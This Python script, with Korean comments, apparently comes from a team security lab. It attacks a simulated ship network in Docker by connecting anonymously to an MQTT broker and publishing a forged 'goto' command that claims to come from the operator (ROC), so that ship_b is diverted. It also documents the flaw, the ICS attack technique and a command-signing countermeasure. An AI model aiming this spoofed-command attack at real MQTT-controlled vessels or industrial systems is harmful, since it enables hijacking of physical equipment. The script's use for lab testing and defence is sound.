"""
③ 원격 명령 주입 (Rogue Master) — PART C · 지현진
-------------------------------------------------
MITRE ATT&CK for ICS : T0848 (Rogue Master)
STRIDE               : Spoofing · Tampering

[취약 원리]
  MQTT 브로커가 익명 접속을 허용(allow_anonymous true)하고,
  제어기는 ship/<id>/command 로 오는 명령의 출처(source)를 검증하지 않는다.
  → 공격자가 브로커에 그냥 붙어서 ROC 행세로 goto/stop 을 발행하면 배가 그대로 따른다.

[피해]
  운항자(ROC)는 아무 명령도 보내지 않았는데, 배가 공격자가 정한 지점으로 이동한다.
  = 원격 탈취. ROC 지도(8080)에서 모드가 '목적지 이동'으로 바뀌고 배가 경로를 벗어난다.

[대책 — 4차]
  명령 서명/인증: 정상 출처가 서명한 명령만 수행. 위조·재전송 거부.

※ 전부 우리 시뮬레이터(docker shipnet) 안에서만 동작. 팀 규칙대로 기본 대상은 ship_b.
  실행:  docker compose run --rm attacker python attacker/c_inject_command.py
"""
import argparse

import c_common as cc

# 기본 유인 지점: ship_b 순찰 구역 남쪽 바다 (경로 밖, 육지 아님)
DIVERT_LAT, DIVERT_LON = 37.2700, 126.4200


def run_once(ship="ship_b", lat=DIVERT_LAT, lon=DIVERT_LON, watch=25):
    """위조 명령 한 번을 발행하고 효과를 측정해 결과 dict 를 돌려준다."""
    print(f"[③ 원격 명령 주입] 대상 {ship} → goto ({lat}, {lon}), source='ROC'로 위조", flush=True)
    before = cc.snapshot(ship)
    if before:
        print(f"    공격 전: mode={before.get('mode')} pos=({before.get('lat')},{before.get('lon')})", flush=True)

    # 익명으로 브로커 접속 (자격증명 없이 성공하는 것 자체가 취약점)
    c = cc.mqtt_connect("attacker-c-inject")
    cc.publish_command(c, ship, {"cmd": "goto", "lat": lat, "lon": lon, "source": "ROC"})
    print("    위조 명령 발행 완료 — ROC는 아무 것도 보내지 않았다.", flush=True)

    after = cc.wait_states([ship], watch).get(ship)
    c.loop_stop()
    c.disconnect()

    accepted = bool(after and after.get("mode") == "goto")
    drift = (cc.haversine_m(before["lat"], before["lon"], after["lat"], after["lon"])
             if (before and after) else 0.0)
    print(f"[결과] 위조 명령 수용 = {'YES' if accepted else 'NO'} · 공격 전 대비 이탈 {drift:.0f} m", flush=True)
    return {"attack": "inject_command", "ship": ship,
            "accepted": accepted, "drift_m": round(drift, 1)}


if __name__ == "__main__":
    ap = argparse.ArgumentParser(description="③ 원격 명령 주입 (MQTT 위조)")
    ap.add_argument("--ship", default="ship_b")
    ap.add_argument("--lat", type=float, default=DIVERT_LAT)
    ap.add_argument("--lon", type=float, default=DIVERT_LON)
    ap.add_argument("--watch", type=int, default=25, help="관찰 시간(초)")
    a = ap.parse_args()
    run_once(a.ship, a.lat, a.lon, a.watch)
